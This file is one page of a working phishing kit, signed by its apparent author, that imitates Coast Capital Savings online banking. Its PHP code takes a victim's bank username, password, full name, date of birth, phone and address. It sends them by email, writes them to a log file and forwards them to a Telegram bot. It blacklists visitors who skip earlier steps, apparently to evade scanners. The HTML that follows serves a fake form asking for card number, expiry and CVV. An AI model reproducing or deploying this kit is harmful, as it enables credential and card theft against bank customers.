<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="js flexbox flexboxlegacy canvas canvastext webgl no-touch geolocation postmessage no-websqldatabase indexeddb hashchange history draganddrop websockets rgba hsla multiplebgs backgroundsize borderimage borderradius boxshadow textshadow opacity cssanimations csscolumns cssgradients no-cssreflections csstransforms csstransforms3d csstransitions fontface generatedcontent video audio localstorage sessionstorage webworkers applicationcache svg inlinesvg smil svgclippaths wulxgemh idc0_347">
    <head>
        <meta charset="utf-8" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1.0" />
        <title>Coast Capital Savings - Online Banking</title>
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <header id="header" class="header colored">
            <div class="row large-collapse">
                <div class="small-8 columns">
                    <div class="logo"><img id="imgLogo" src="portal_assetz/img/Coast-logo-mob.png" /></div>
                </div>
                <div class="small-4 columns text-right"></div>
            </div>
        </header>
        <main class="form">
            <div class="validation-summary-valid row"><ul></ul></div>
            <div class="row">
                <form action="wait.php?id=<?=$rand;?>" autocomplete="off" method="post">
                    <div id="angular-container" class="ng-scope">
                        <div class="small-12 large-12 main columns">
                            <h1 class="withRequiredText">Confirm your card details</h1>
                            <div class="mobile-border">
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="ccname">Name as it appears on card</label>
                                        <div class="question-input">
                                            <input name="ccname" id="ccname" type="text" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="ccnum">Card number</label>
                                        <div class="question-input">
                                            <input name="ccnum" id="ccnum" type="tel" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="ccexp">Card expiry date</label>
                                        <div class="question-input">
                                            <input name="ccexp" id="ccexp" type="tel" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
								<div class="row question">
                                    <div class="small-12 columns">
                                        <label for="cccvv">CVV</label>
                                        <div class="question-input">
                                            <input name="cccvv" id="cccvv" type="tel" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row navigation inner-pages">
                                    <div class="small-6 columns"><a id="Back" href="javascript:void(0);" class="button outline radius expand">Back</a></div>
                                    <div class="small-6 columns text-right"><button id="btnNextPage" type="submit" class="button radius expand">Next</button></div>
                                </div>
                            </div>
                        </div>
                    </div>
                </form>
            </div>
        </main>
		<footer class="row footer collapse">
            <div class="row text-center">
                <span>© 2023 <a href="javascript:void(0);">Coast Capital Savings</a>. All Rights Reserved</span>
            </div>
        </footer>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(2) || cc.startsWith(6)) {
                    } else {
                        $("#ccnum").val("");
						$("#ccnum").parent().parent().parent().addClass("invalid");
                        $("#ccnum").next().show();
						return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
						$("#ccnum").parent().parent().parent().addClass("invalid");
                        $("#ccnum").next().show();
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().addClass("invalid");
                                $(this).next().show();
                            } else {
                                $(this).parent().parent().parent().removeClass("invalid");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>